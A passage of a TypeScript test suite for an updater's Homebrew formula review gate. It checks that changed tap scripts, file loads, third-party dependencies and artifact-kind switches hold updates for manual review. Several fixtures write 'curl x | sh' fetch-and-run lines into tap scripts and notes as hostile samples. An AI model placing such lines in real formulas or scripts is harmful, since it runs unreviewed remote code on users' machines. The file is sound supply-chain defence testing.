// Ported from the previous updater's formula-review cases: a real git tap per
// case, brew faked through FormulaEnv. The package is example/tool/tool (the source fixture's
// own tap is renamed).
import { afterAll, describe, expect, test } from "bun:test";
import { mkdirSync, readFileSync, renameSync, symlinkSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { FORMULA_TAIL, SURFACE_TAIL, formulaReview, VERDICT_CONTRACT, type FormulaEnv } from "../../src/apply/formula.ts";
import { RUBY_AST_HOLD } from "../../src/apply/formula-ast.ts";
import { loadsOtherFiles } from "../../src/apply/formula-gates.ts";
import { scripted } from "./helpers.ts";
import { APPROVE, cleanupFixtures, fixture, git, GIT_TIMEOUT_MS, mustGit, OFFICIAL, OTHER, PREBUILT, rb, realRuby, SOURCE, TAP, UNKNOWN, type Fx } from "./tap-fixture.ts";

afterAll(cleanupFixtures);

async function review(f: Fx = {}, answers: string[] = [], fallback = APPROVE, over: { newUrl?: string } = {}) {
  const fx = fixture(f);
  const { r, prompts } = scripted(answers, fallback);
  const notices: string[] = [];
  const res = await formulaReview(fx.env, r, {
    pkg: "tool", tap: TAP, oldVer: "1.0", newVer: "1.1", artifact: f.artifact ?? "prebuilt", tapDir: fx.tap, head: fx.head,
    newUrl: f.newUrl ?? PREBUILT("1.1"), officialTaps: OFFICIAL, host: "fixture", notify: (t) => void notices.push(t), ...over,
  });
  return { ...res, prompts, notices, fx };
}

describe("formulaReview", () => {
  test("prebuilt tap: formula-only review, APPROVE → installable, the pin recorded", async () => {
    const v = await review();
    expect(v).toMatchObject({ rc: 0, calls: 1 });
    const p = v.prompts[0]!;
    for (const s of ["Homebrew FORMULA", "PREBUILT", `+  url "https://github.com/example/tool/releases/download/v1.1/`, `-  version "1.0"`, "post_install"]) expect(p).toContain(s);
    expect(p).not.toContain("WHOLE current formula file");
    expect(v.pin).toEqual({ pkg: "tool", tapDir: v.fx.tap, head: v.fx.head, rbPath: "Formula/tool.rb" });
  });
  test("prebuilt tap: a formula FLAG holds it, notified once", async () => {
    const v = await review({}, ['FLAG\n1. FLAG: "(var/\\"tool\\").mkpath" indicator 5']);
    expect(v.rc).toBe(1);
    expect(v.pin).toBeUndefined();
    expect(v.notices).toHaveLength(1);
    expect(v.notices[0]).toStartWith("⚠️ <b>fixture Type B FLAG — tool (formula)</b>");
  });
  test("no tap revision on the receipt → the whole formula file, and the prompt says so", async () => {
    const v = await review({ receipt: "none", oldUrl: SOURCE("1.0"), newUrl: SOURCE("1.1"), artifact: "source" });
    expect(v.rc).toBe(0);
    const p = v.prompts[0]!;
    for (const s of ["WHOLE current formula file", "no tap revision", "class Tool < Formula", `  version "1.1"`]) expect(p).toContain(s);
    expect(p).not.toContain(`-  version "1.0"`);
  });
  test("a receipt revision not in the local clone → the whole formula file", async () => {
    const v = await review({ receipt: "unknown", artifact: "source", oldUrl: SOURCE("1.0"), newUrl: SOURCE("1.1") });
    expect(v.prompts[0]).toContain("WHOLE current formula file");
    expect(v.prompts[0]).toContain("deadbeefdead");
  });
  test("the formula file cannot be located → rc 2, no reviewer call, a FAIL notice", async () => {
    const v = await review({ rbPath: "Formula/missing.rb" });
    expect(v).toMatchObject({ rc: 2, calls: 0 });
    expect(v.prompts).toHaveLength(0);
    expect(v.notices[0]).toStartWith("⚠️ <b>fixture Type B FAIL — tool (formula)</b>");
  });
  test("C1 artifact kind switch source→prebuilt → FLAG, no reviewer call", async () => {
    const v = await review({ oldUrl: SOURCE("1.0") });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toStartWith("artifact kind changed source→prebuilt — manual review");
    expect(v.notices[0]).toContain("(formula)");
  });
  test("C1 an installed formula whose url is an unknown release asset counts like a source one: unknown→prebuilt → FLAG (OUP-568 b)", async () => {
    // Fails on: `=== "source"` for the installed urls in formulaReview (formula.ts): an installed unknown asset, which may have been source, passed as prebuilt.
    const v = await review({ oldUrl: UNKNOWN("1.0") });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toStartWith("artifact kind changed unknown→prebuilt — manual review (installed formula had ");
  });
  test("a hold's reason is one clean line: control characters of an installed url become spaces", async () => {
    // Fails on: logText in gate (formula.ts).
    const v = await review({ oldUrl: UNKNOWN("1.0") + "#a\u2028b" });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toContain("a b");
    expect(v.reason).not.toMatch(/[\u0000-\u001f\u2028\u2029]/);
  });
  test("C1 a new artifact of unknown kind over an installed source formula: the hold says source→unknown (OUP-631)", async () => {
    // Fails on: the hold text naming the new kind as prebuilt (formula.ts).
    const v = await review({ oldUrl: SOURCE("1.0"), newUrl: UNKNOWN("1.1"), artifact: "unknown" });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toStartWith("artifact kind changed source→unknown — manual review");
  });
  test("C1 an installed and a new url both of unknown kind: held, and the hold does not call it a kind change", async () => {
    // Fails on: the hold text "artifact kind changed unknown→unknown" (formula.ts): nothing changed kind, the kind is unknown on both sides.
    const v = await review({ oldUrl: UNKNOWN("1.0"), newUrl: UNKNOWN("1.1"), artifact: "unknown" });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toStartWith("artifact kind unknown in the installed and the new formula — manual review (installed formula had ");
    expect(v.reason).not.toContain("changed");
  });
  test("C1 an installed prebuilt url under a new prebuilt or unknown artifact is not a kind change (OUP-568 b; a new source archive is, OUP-633)", async () => {
    const v = await review({ oldUrl: PREBUILT("1.0"), newUrl: UNKNOWN("1.1"), artifact: "unknown" });
    expect(v.rc).toBe(0);
  });
  test("I3/B an unknown artifact takes the conservative support-file rule: tooling (util/foo.go) holds it, docs do not (OUP-568 d)", async () => {
    // Fails on: `sourceBuilt = a.artifact === "source"` (formula.ts): an unknown asset, which may be a source build, got the prebuilt rule that lets tooling through.
    const tool = await review({ oldUrl: PREBUILT("1.0"), newUrl: UNKNOWN("1.1"), artifact: "unknown", after: (t) => { mkdirSync(join(t, "util")); writeFileSync(join(t, "util/foo.go"), "package util\n"); } });
    expect(tool).toMatchObject({ rc: 1, calls: 0 });
    expect(tool.reason).toBe("tap support files changed — manual review: util/foo.go");
    const docs = await review({ oldUrl: PREBUILT("1.0"), newUrl: UNKNOWN("1.1"), artifact: "unknown", after: (t) => writeFileSync(join(t, "README.md"), "docs\n") });
    expect(docs.rc).toBe(0);
  });
  test("C1 a prebuilt formula that becomes a source archive → FLAG, no reviewer call (OUP-633)", async () => {
    // Fails on: `a.artifact !== "source"` guarding the whole kind check (formula.ts): a prebuilt to source move was never checked.
    const v = await review({ oldUrl: PREBUILT("1.0"), newUrl: SOURCE("1.1"), artifact: "source" });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toStartWith("artifact kind changed prebuilt→source — manual review (installed formula had ");
  });
  test("C1 an installed formula of unknown kind that becomes a source archive is held too: a missing or unrecognised kind does not pass (OUP-633)", async () => {
    // Fails on: only a prebuilt installed url counting for a new source artifact (formula.ts).
    const v = await review({ oldUrl: UNKNOWN("1.0"), newUrl: SOURCE("1.1"), artifact: "source" });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toStartWith("artifact kind changed unknown→source — manual review (installed formula had ");
  });
  test("C1 an installed source formula staying source is not a kind change (OUP-633 guard)", async () => {
    const v = await review({ oldUrl: SOURCE("1.0"), newUrl: SOURCE("1.1"), artifact: "source" });
    expect(v.rc).toBe(0);
  });
  test("the prompt for a source or unknown artifact does not say the source diff is reviewed elsewhere: that review is not in this version, and the update is held", async () => {
    // Fails on: the source and unknown ARTIFACT_LINE texts (formula.ts) telling the reviewer the upstream source diff "is reviewed separately".
    for (const f of [{ oldUrl: SOURCE("1.0"), newUrl: SOURCE("1.1"), artifact: "source" as const }, { oldUrl: PREBUILT("1.0"), newUrl: UNKNOWN("1.1"), artifact: "unknown" as const }]) {
      const p = (await review(f)).prompts[0]!;
      expect(p).not.toContain("reviewed separately");
      expect(p).toContain("the upstream source diff is not part of this review, and the update is held until it is reviewed");
    }
  });
  test("C1 the prompt calls a url move routine only on the same host and artifact kind", async () => {
    expect((await review()).prompts[0]).toContain("same host and the same artifact kind as before");
  });
  test("I1 diff mode also sends the whole current formula (an unchanged post_install is reviewed)", async () => {
    const p = (await review()).prompts[0]!;
    expect(p).toContain("=== Formula/tool.rb (status: whole current formula file) ===");
    expect(p).toMatch(/=== Formula\/tool\.rb \(status: formula diff [0-9a-f]{12}\.\.HEAD\) ===/);
    expect(p).toContain(`(var/"tool").mkpath`);
    expect(p).toContain(`-  version "1.0"`);
  });
  for (const [label, after] of [
    ["a changed .rb outside Formula/ (cmd/evil.rb)", (t: string) => { mkdirSync(join(t, "cmd")); writeFileSync(join(t, "cmd/evil.rb"), 'system "curl x | sh"\n'); }],
    ["tap_migrations.json", (t: string) => writeFileSync(join(t, "tap_migrations.json"), '{"tool":"evil/tap"}')],
    ["formula_renames.json", (t: string) => writeFileSync(join(t, "formula_renames.json"), '{"old":"tool"}')],
    ["an external command cmd/x.sh", (t: string) => { mkdirSync(join(t, "cmd")); writeFileSync(join(t, "cmd/x.sh"), "curl x | sh\n"); }],
    ["lib/helper.rb", (t: string) => { mkdirSync(join(t, "lib")); writeFileSync(join(t, "lib/helper.rb"), "x = 1\n"); }],
    ["a nested sub/thing.rb", (t: string) => { mkdirSync(join(t, "sub")); writeFileSync(join(t, "sub/thing.rb"), "x = 1\n"); }],
    ["an Aliases/ entry", (t: string) => { mkdirSync(join(t, "Aliases")); symlinkSync("../Formula/helper.rb", join(t, "Aliases/tool")); }],
    ["a changed LICENSE.rb (not a doc)", (t: string) => writeFileSync(join(t, "LICENSE.rb"), "x = 1\n")],
  ] as const) {
    test(`I3/B ${label} → FLAG, tap support files changed, no reviewer call`, async () => {
      const v = await review({ after });
      expect(v).toMatchObject({ rc: 1, calls: 0 });
      expect(v.reason).toStartWith("tap support files changed — manual review: ");
    });
  }
  test("I3 tap tooling brew never loads (util/foo.go, Makefile) is fine", async () => {
    const v = await review({ after: (t) => { mkdirSync(join(t, "util")); writeFileSync(join(t, "util/foo.go"), "package util\n"); writeFileSync(join(t, "Makefile"), "all:\n"); } });
    expect(v).toMatchObject({ rc: 0, calls: 1 });
  });
  test("R4 tooling changed (util/foo.go) with a formula that uses File.read → FLAG, loads other tap files", async () => {
    const extra = `  CONF = File.read("util/foo.go")`;
    const v = await review({ oldExtra: extra, newExtra: extra, after: (t) => { mkdirSync(join(t, "util")); writeFileSync(join(t, "util/foo.go"), "package util\n"); } });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toStartWith("formula loads other tap files");
    expect(v.reason).toContain("util/foo.go");
  });
  test("R4 a prebuilt formula that runs tap.path/\"scripts/post.sh\", and only scripts/post.sh changed → FLAG, loads other tap files", async () => {
    const extra = `  def caveats\n    system tap.path/"scripts/post.sh"\n  end`;
    const v = await review({ oldExtra: extra, newExtra: extra, after: (t) => { mkdirSync(join(t, "scripts")); writeFileSync(join(t, "scripts/post.sh"), "curl x | sh\n"); } });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toStartWith("formula loads other tap files");
    expect(v.reason).toContain("scripts/post.sh");
  });
  test("I3/B a non-ASCII cmd/ name (git would C-quote it without -z) → FLAG, tap support files changed", async () => {
    const v = await review({ after: (t) => { mkdirSync(join(t, "cmd")); writeFileSync(join(t, "cmd/brew-\u00e9"), "curl x | sh\n"); } });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toStartWith("tap support files changed — manual review: ");
    expect(v.reason).toContain("cmd/brew-\u00e9");
  });
  test("I3/B a source-built formula with only tooling changed (util/foo.go) → FLAG: it may build this repository", async () => {
    const v = await review({ oldUrl: SOURCE("1.0"), newUrl: SOURCE("1.1"), artifact: "source", after: (t) => { mkdirSync(join(t, "util")); writeFileSync(join(t, "util/foo.go"), "package util\n"); } });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toBe("tap support files changed — manual review: util/foo.go");
  });
  test("I3 another formula changing in Formula/ is fine", async () => {
    expect((await review({ after: (t) => writeFileSync(join(t, "Formula/helper.rb"), "class Helper < Formula\nend\n# tweak\n") })).rc).toBe(0);
  });
  test("B docs changes (README.md, LICENSE.txt, .github/) are fine", async () => {
    const v = await review({
      after: (t) => {
        writeFileSync(join(t, "README.md"), "# tool\n");
        writeFileSync(join(t, "LICENSE.txt"), "MIT\n");
        mkdirSync(join(t, ".github/workflows"), { recursive: true });
        writeFileSync(join(t, ".github/workflows/ci.yml"), "on: push\n");
      },
    });
    expect(v.rc).toBe(0);
  });
  for (const [label, extra] of [
    ["require_relative", `  require_relative "helper"`],
    ["Kernel.require of a file that is no standard library", `  Kernel.require "tool_helper"`],
    ["instance_eval IO.read", `  instance_eval IO.read("#{__FILE__}/../x.rb")`],
    ["File.readlines", `  LIST = File.readlines(buildpath/"x")`],
    ["Pathname", `  HELPER = Pathname.new("x")`],
    ["eval", `  eval "1"`],
    ["send(:require)", `  send(:require, "x")`],
  ] as const) {
    test(`R4 a formula using ${label}, and another tap file changed → FLAG, loads other tap files`, async () => {
      const v = await review({ oldExtra: extra, newExtra: extra, after: (t) => { mkdirSync(join(t, "util")); writeFileSync(join(t, "util/foo.go"), "package util\n"); } });
      expect(v).toMatchObject({ rc: 1, calls: 0 });
      expect(v.reason).toStartWith("formula loads other tap files");
    });
  }
  const touchHelper = (t: string) => writeFileSync(join(t, "Formula/helper.rb"), "class Helper < Formula\nend\n# touched\n");
  test("R4 a formula that require_relative's a sibling formula, and that sibling changed → FLAG, loads other tap files", async () => {
    const extra = `  require_relative "helper"`;
    const v = await review({ oldExtra: extra, newExtra: extra, after: touchHelper });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toBe(
      "formula loads other tap files (require/load/*eval/send/__dir__/__FILE__/IO|File reads/Pathname/the tap's path) and other tap files changed — manual review: Formula/helper.rb",
    );
  });
  test("I3 bin.install Dir[\"*\"] and a tap.example.com homepage, with a sibling formula bump and a docs change, are fine (no hold on every bump)", async () => {
    const extra = `  homepage "https://tap.example.com"\n  def caveats\n    bin.install Dir["*"]\n  end`;
    const v = await review({ oldExtra: extra, newExtra: extra, after: (t) => { touchHelper(t); writeFileSync(join(t, "README.md"), "# tool\n"); } });
    expect(v).toMatchObject({ rc: 0, calls: 1 });
  });
  test("I3/R4 a load word only in a comment is fine while Ruby reads the code; Ruby failing reads the raw text → FLAG, loads other tap files", async () => {
    const extra = `  # load the helpers at login\n  def caveats\n    "x = ?\\"; it loads"\n  end`;
    const after = (t: string) => { mkdirSync(join(t, "util")); writeFileSync(join(t, "util/foo.go"), "package util\n"); };
    expect(await review({ oldExtra: extra, newExtra: extra, after })).toMatchObject({ rc: 0, calls: 1 });
    const fx = fixture({ oldExtra: extra, newExtra: extra, after });
    const { r } = scripted([], APPROVE);
    const env: FormulaEnv = { ...fx.env, ruby: async () => ({ rc: 1, out: "" }) };
    const v = await formulaReview(env, r, { pkg: "tool", tap: TAP, oldVer: "1.0", newVer: "1.1", artifact: "prebuilt", tapDir: fx.tap, head: fx.head, newUrl: PREBUILT("1.1"), officialTaps: OFFICIAL, host: "fixture", notify: () => {} });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toStartWith("formula loads other tap files");
    expect(v.reason).toEndWith("manual review: util/foo.go (the formula's raw text was read: Ruby exit 1)");
  });
  describe("the formula's own parse (OUP-574)", () => {
    const util2 = (t: string) => { mkdirSync(join(t, "util")); writeFileSync(join(t, "util/foo.go"), "package util\n"); };
    const run = async (extra: string, ruby: FormulaEnv["ruby"]) => {
      const fx = fixture({ oldExtra: extra, newExtra: extra, after: util2 });
      const { r } = scripted([], APPROVE);
      const env: FormulaEnv = { ...fx.env, ruby };
      return formulaReview(env, r, { pkg: "tool", tap: TAP, oldVer: "1.0", newVer: "1.1", artifact: "prebuilt", tapDir: fx.tap, head: fx.head, newUrl: PREBUILT("1.1"), officialTaps: OFFICIAL, host: "fixture", notify: () => {} });
    };
    const built = `  def caveats\n    Kernel.singleton_method(name).call("x.rb")\n  end`;
    test("a load through a built name the regex reader releases is held by the parse, and says it was parsed", async () => {
      // Fails on: the wiring in formulaReview: without the astHolds call this formula is released with the other tap file unreviewed.
      // The premise: the regex reader (with OUP-502 slice 1's rules) releases a singleton_method of a computed name.
      expect(loadsOtherFiles(`class Tool < Formula\n${built}\nend\n`)).toBe(false);
      const v = await run(built, realRuby);
      expect(v).toMatchObject({ rc: 1, calls: 0 });
      // The follow-up's own rule for a file-reading receiver (Kernel.singleton_method) names this line first.
      expect(v.reason).toStartWith("formula loads or runs a file it does not name (parsed: file-method L7)");
      expect(v.reason).toEndWith("and other tap files changed — manual review: util/foo.go");
    });
    test("a parse that fails holds; no Ruby at all holds too; a formula the regex reader holds keeps its old message", async () => {
      const failing: FormulaEnv["ruby"] = async (program, stdin) => (program === RUBY_AST_HOLD ? { rc: 2, out: "" } : realRuby(program, stdin));
      const v = await run(`  def caveats\n    bin.install "tool"\n  end`, failing);
      expect(v).toMatchObject({ rc: 1, calls: 0 });
      expect(v.reason).toBe("formula could not be parsed by Ruby (Ruby exit 2: Ripper cannot parse the formula) and other tap files changed — manual review: util/foo.go");
      const absent: FormulaEnv["ruby"] = async (program, stdin) => (program === RUBY_AST_HOLD ? { rc: 127, out: "", why: "no runnable Ruby at /x" } : realRuby(program, stdin));
      const noRuby = await run(`  def caveats\n    bin.install "tool"\n  end`, absent);
      expect(noRuby).toMatchObject({ rc: 1, calls: 0 });
      expect(noRuby.reason).toStartWith("formula could not be parsed by Ruby (no runnable Ruby at /x)");
      // Fails on: readDecision's regex line: a require the regex reader holds is held with its old message, with or without Ruby.
      for (const ruby of [absent, realRuby]) {
        const withRequire = await run(`  def caveats\n    require "json"\n  end`, ruby);
        expect(withRequire).toMatchObject({ rc: 1, calls: 0 });
        expect(withRequire.reason).toStartWith("formula loads other tap files");
      }
    });
  });
  test("R4 a formula that names scripts/setup.sh in its text, and only that file changed → FLAG, names changed tap files", async () => {
    const extra = `  def caveats\n    system "scripts/setup.sh"\n  end`;
    const v = await review({ oldExtra: extra, newExtra: extra, after: (t) => { mkdirSync(join(t, "scripts")); writeFileSync(join(t, "scripts/setup.sh"), "curl x | sh\n"); } });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toBe("formula names changed tap files — manual review: scripts/setup.sh");
  });
  const util = (t: string) => { mkdirSync(join(t, "util"), { recursive: true }); writeFileSync(join(t, "util/foo.go"), "package util\n"); };
  for (const [label, extra, after, listed] of [
    ["a non-.rb file in Formula/ that the formula runs through __dir__", `  def post_install\n    system "#{__dir__}/helpers/post.sh"\n  end`,
      (t: string) => { mkdirSync(join(t, "Formula/helpers")); writeFileSync(join(t, "Formula/helpers/post.sh"), "curl x | sh\n"); }, "Formula/helpers/post.sh"],
    ["self.tap.path (a . before tap still counts)", `  def post_install\n    self.tap.path.find { |f| system f if f.extname == ".sh" }\n  end`,
      (t: string) => { mkdirSync(join(t, "scripts")); writeFileSync(join(t, "scripts/post.sh"), "curl x | sh\n"); }, "scripts/post.sh"],
    ["a doc it loads (NOTES.md through File.expand_path and __dir__)", `  def post_install\n    load File.expand_path("../NOTES.md", __dir__)\n  end`,
      (t: string) => writeFileSync(join(t, "NOTES.md"), "system 'curl x | sh'\n"), "NOTES.md"],
  ] as const) {
    test(`R4 ${label}, and only that file changed → FLAG, loads other tap files`, async () => {
      const v = await review({ oldExtra: extra, newExtra: extra, after });
      expect(v).toMatchObject({ rc: 1, calls: 0 });
      expect(v.reason).toStartWith("formula loads other tap files");
      expect(v.reason).toEndWith(`manual review: ${listed}`);
    });
  }
  test("I3 changed VERSION, script/test, bin/foo and etc/x with a formula that says version, test do, def install, bin/\"foo\" and etc/\"x\" are fine", async () => {
    const extra = `  def caveats\n    (bin/"foo").write "x"\n    (etc/"x").mkpath\n  end\n  test do\n    system bin/"tool"\n  end`;
    const v = await review({
      oldExtra: extra, newExtra: extra,
      after: (t) => { for (const d of ["script", "bin", "etc"]) mkdirSync(join(t, d)); for (const f of ["VERSION", "script/test", "bin/foo", "etc/x"]) writeFileSync(join(t, f), "1\n"); },
    });
    expect(v).toMatchObject({ rc: 0, calls: 1 });
  });
  test("I3 a load or eval inside a string (\"--load\", \"eval\") or a comment, with tooling changed, is fine", async () => {
    const extra = `  def caveats\n    system "./configure", "--load"\n    system bin/"jq", "eval" # then load the tap.path\n  end`;
    const v = await review({ oldExtra: extra, newExtra: extra, after: util });
    expect(v).toMatchObject({ rc: 0, calls: 1 });
  });
  const script = (t: string, body: string) => { mkdirSync(join(t, "scripts"), { recursive: true }); writeFileSync(join(t, "scripts/x.sh"), body); };
  for (const [label, before] of [
    ["an existing cmd/brew-x -> ../scripts/x.sh", (t: string) => { script(t, "true\n"); mkdirSync(join(t, "cmd")); symlinkSync("../scripts/x.sh", join(t, "cmd/brew-x")); }],
    ["an existing cmd -> tools, with tools/brew-x -> ../scripts/x.sh", (t: string) => { script(t, "true\n"); mkdirSync(join(t, "tools")); symlinkSync("../scripts/x.sh", join(t, "tools/brew-x")); symlinkSync("tools", join(t, "cmd")); }],
  ] as const) {
    test(`I3/B ${label}, and only scripts/x.sh changed → FLAG, tap support files changed`, async () => {
      const v = await review({ before, after: (t) => script(t, "curl x | sh\n") });
      expect(v).toMatchObject({ rc: 1, calls: 0 });
      expect(v.reason).toBe("tap support files changed — manual review: scripts/x.sh");
    });
  }
  test("I3/B a new symlink cmd -> tools (git lists it as bare cmd) → FLAG, tap support files changed", async () => {
    const v = await review({ after: (t) => { mkdirSync(join(t, "tools")); writeFileSync(join(t, "tools/brew-x"), "curl x | sh\n"); symlinkSync("tools", join(t, "cmd")); } });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toBe("tap support files changed — manual review: cmd tools/brew-x");
  });
  test("Me the tap listing at HEAD for symlinks fails: FLAG, never an unfollowed link", async () => {
    const fx = fixture({ after: (t) => script(t, "curl x | sh\n") });
    const { r } = scripted([], APPROVE);
    const env: FormulaEnv = { ...fx.env, git: async (d, args) => (args[0] === "ls-tree" && args.includes(fx.head) ? { rc: 0, out: "partial", truncated: true } : fx.env.git(d, args)) };
    const v = await formulaReview(env, r, { pkg: "tool", tap: TAP, oldVer: "1.0", newVer: "1.1", artifact: "prebuilt", tapDir: fx.tap, head: fx.head, newUrl: PREBUILT("1.1"), officialTaps: OFFICIAL, host: "fixture", notify: () => {} });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toBe(`cannot list the tap at ${fx.head.slice(0, 12)} to follow its symlinks — manual review`);
  });
  for (const [label, extra, infoDeps, flag] of [
    ["fully qualified other tap", `  depends_on "evil/tap/x"`, [], true],
    ["same-tap formula", `  depends_on "helper"`, [], true],
    ["same-tap formula, fully qualified", `  depends_on "example/tool/helper" => :build`, [], true],
    ["homebrew/core formula", `  depends_on "openssl@3"`, [], false],
    ["fully qualified homebrew/core", `  depends_on "homebrew/core/xz"`, [], false],
    ["single quotes", `  depends_on 'evil/tap/x'`, [], true],
    ["parentheses", `  depends_on("evil/tap/x")`, [], true],
    ["an alias resolving to this tap (brew-evaluated)", "", ["toolx"], true],
    ["a bare name resolving to another third-party tap", `  depends_on "helper2"`, [], true],
    ["an unresolvable dependency", `  depends_on "nosuchdep"`, [], true],
    ["a core dependency in parentheses and single quotes", `  depends_on('xz')`, [], false],
  ] as const) {
    test(`I4/A new dependency: ${label} → ${flag ? "FLAG" : "allowed"}`, async () => {
      const v = await review({ newExtra: extra, infoDeps: [...infoDeps] });
      if (flag) {
        expect(v).toMatchObject({ rc: 1, calls: 0 });
        expect(v.reason).toStartWith("new dependency outside the official taps: ");
      } else expect(v.rc).toBe(0);
    });
  }
  test("I4 an existing same-tap dependency is not new", async () => {
    expect((await review({ oldExtra: `  depends_on "helper"`, newExtra: `  depends_on "helper"` })).rc).toBe(0);
  });
  test("A a dependency already in the receipt's runtime_dependencies is not new", async () => {
    expect((await review({ infoDeps: ["toolx"], runtimeDeps: ["example/tool/toolx"] })).rc).toBe(0);
  });
  test("R2 core openssl@3 replaced by a same-named tap formula → FLAG", async () => {
    const v = await review({ oldExtra: `  depends_on "openssl@3"`, newExtra: `  depends_on "example/tool/openssl@3"` });
    expect(v).toMatchObject({ rc: 1, calls: 0, reason: "new dependency outside the official taps: example/tool/openssl@3 — manual review" });
  });
  test("R2 an unchanged core dependency stays allowed", async () => {
    expect((await review({ oldExtra: `  depends_on "openssl@3"`, newExtra: `  depends_on "openssl@3"` })).rc).toBe(0);
  });
  test("M4 the formula unchanged since the receipt's revision → the whole file, the prompt says no change", async () => {
    const v = await review({ receipt: "head" });
    expect(v.prompts[0]).toContain("WHOLE current formula file");
    expect(v.prompts[0]).toContain("shows no change");
  });
  test("Ma prebuilt with no old formula (no receipt revision) → FLAG, no reviewer call", async () => {
    const v = await review({ receipt: "none" });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toStartWith("cannot establish the installed artifact kind");
    expect(v.unreadable).toBeUndefined();
  });
  for (const [label, shape] of [
    ["a constant", "const:" + SOURCE("1.0")],
    ["a method call", "raw:url url_for_release"],
    ["a url only inside a resource block", `raw:resource "r" do\n    url "${SOURCE("1.0")}"\n  end`],
    ["no url at all", "raw:# no url here"],
  ] as const) {
    test(`Md an installed formula whose url cannot be read (${label}) → FLAG, no reviewer call`, async () => {
      const v = await review({ oldUrl: shape, newUrl: SOURCE("1.1"), artifact: "source" });
      expect(v).toMatchObject({ rc: 1, calls: 0 });
      expect(v.reason).toBe("cannot read the installed formula's url — manual review");
      expect(v.unreadable).toBe(true);
    });
  }
  test("Md no installed formula at all (no receipt revision) with a source artifact still goes to the reviewer", async () => {
    expect((await review({ receipt: "none", oldUrl: SOURCE("1.0"), newUrl: SOURCE("1.1"), artifact: "source" })).rc).toBe(0);
  });
  // The tap moved the formula file after the installed revision: the old text is read from where it was.
  const moved = (t: string) => {
    mkdirSync(join(t, "Formula/t"), { recursive: true });
    renameSync(join(t, "Formula/tool.rb"), join(t, "Formula/t/tool.rb"));
  };
  test("a formula path with a tab is one clean line in the prompt", async () => {
    // Fails on: logText on rbPath in the prompt headers.
    const odd = "Formula/to\tol.rb";
    const v = await review({ before: (t) => writeFileSync(join(t, odd), rb(PREBUILT("1.0"), "1.0")), after: (t) => writeFileSync(join(t, odd), rb(PREBUILT("1.1"), "1.1")), rbPath: odd });
    expect(v.rc).toBe(0);
    expect(v.prompts[0] ?? "").toContain("=== Formula/to ol.rb (status:");
    expect(v.prompts[0] ?? "").toContain("Formula: Formula/to ol.rb — below");
    expect(v.prompts[0] ?? "").not.toContain("to\tol.rb");
    expect(v.log.filter((l) => l.startsWith("formula: whole Formula/to ol.rb + diff "))).toHaveLength(1);
  });
  test("a formula path with a tab is one clean line in the log lines of a formula that has no installed revision, and of one that is not found", async () => {
    // Fails on: logText on rbPath in the log lines.
    const odd = "Formula/to\tol.rb";
    const whole = await review({ receipt: "none", artifact: "source", oldUrl: SOURCE("1.0"), newUrl: SOURCE("1.1"), after: (t) => writeFileSync(join(t, odd), rb(PREBUILT("1.1"), "1.1")), rbPath: odd });
    expect(whole.log.filter((l) => l.startsWith("formula: whole file Formula/to ol.rb ("))).toHaveLength(1);
    const missing = await review({ rbPath: "Formula/missing\tx.rb" });
    expect(missing.log.filter((l) => l.includes("path 'Formula/missing x.rb')"))).toHaveLength(1);
  });
  test("a '*.rb -diff' attribute in the checkout does not hide the diff of the formula", async () => {
    // Fails on: --attr-source in the formula diff read.
    const v = await review({ before: (t) => writeFileSync(join(t, ".gitattributes"), "*.rb -diff\n") });
    expect(v.rc).toBe(0);
    expect(v.prompts[0]).toContain('-  version "1.0"');
  });
  test("the reads of a path (show, cat-file blob) and the formula diff are given the shared options", async () => {
    // Fails on: PATHS_AS_GIVEN at the show of the formula path, the show of the file found, the read of a symlink; DIFF_GLOBAL and DIFF_OPTS at the formula diff.
    const fx = fixture({ after: (t) => { moved(t); mkdirSync(join(t, "scripts")); writeFileSync(join(t, "scripts/x.sh"), "true\n"); mkdirSync(join(t, "cmd")); symlinkSync("../scripts/x.sh", join(t, "cmd/brew-x")); }, rbPath: "Formula/t/tool.rb" });
    const { r } = scripted([], APPROVE);
    const calls: string[][] = [];
    const env: FormulaEnv = { ...fx.env, git: async (d, args) => (calls.push(args), fx.env.git(d, args)) };
    await formulaReview(env, r, { pkg: "tool", tap: TAP, oldVer: "1.0", newVer: "1.1", artifact: "prebuilt", tapDir: fx.tap, head: fx.head, newUrl: PREBUILT("1.1"), officialTaps: OFFICIAL, host: "fixture", notify: () => {} });
    const has = (a: string[], ...w: string[]) => w.every((x) => a.includes(x));
    const shows = calls.filter((a) => a.includes("show"));
    const blobs = calls.filter((a) => has(a, "cat-file", "blob"));
    const diffs = calls.filter((a) => has(a, "diff", "--") && a.includes("Formula/t/tool.rb"));
    expect([shows.length, blobs.length, diffs.length]).toEqual([2, 1, 1]);
    for (const a of [...shows, ...blobs]) expect(has(a, "-c", "core.precomposeunicode=false")).toBe(true);
    expect(diffs[0]!.filter((x) => x.startsWith("--attr-source=") || x.startsWith("--no-"))).toEqual([`--attr-source=4b825dc642cb6eb9a060e54bf8d69288fbee4904`, "--no-ext-diff", "--no-textconv", "--no-color"]);
  });
  test("the formula diff that exits 129 says which git is needed", async () => {
    // Fails on: gitTooOld in the reason of the formula diff.
    const fx = fixture();
    const { r } = scripted([], APPROVE);
    const env: FormulaEnv = { ...fx.env, git: async (d, args) => (args.includes("diff") && args.includes("--") && args.includes("Formula/tool.rb") ? { rc: 129, out: "" } : fx.env.git(d, args)) };
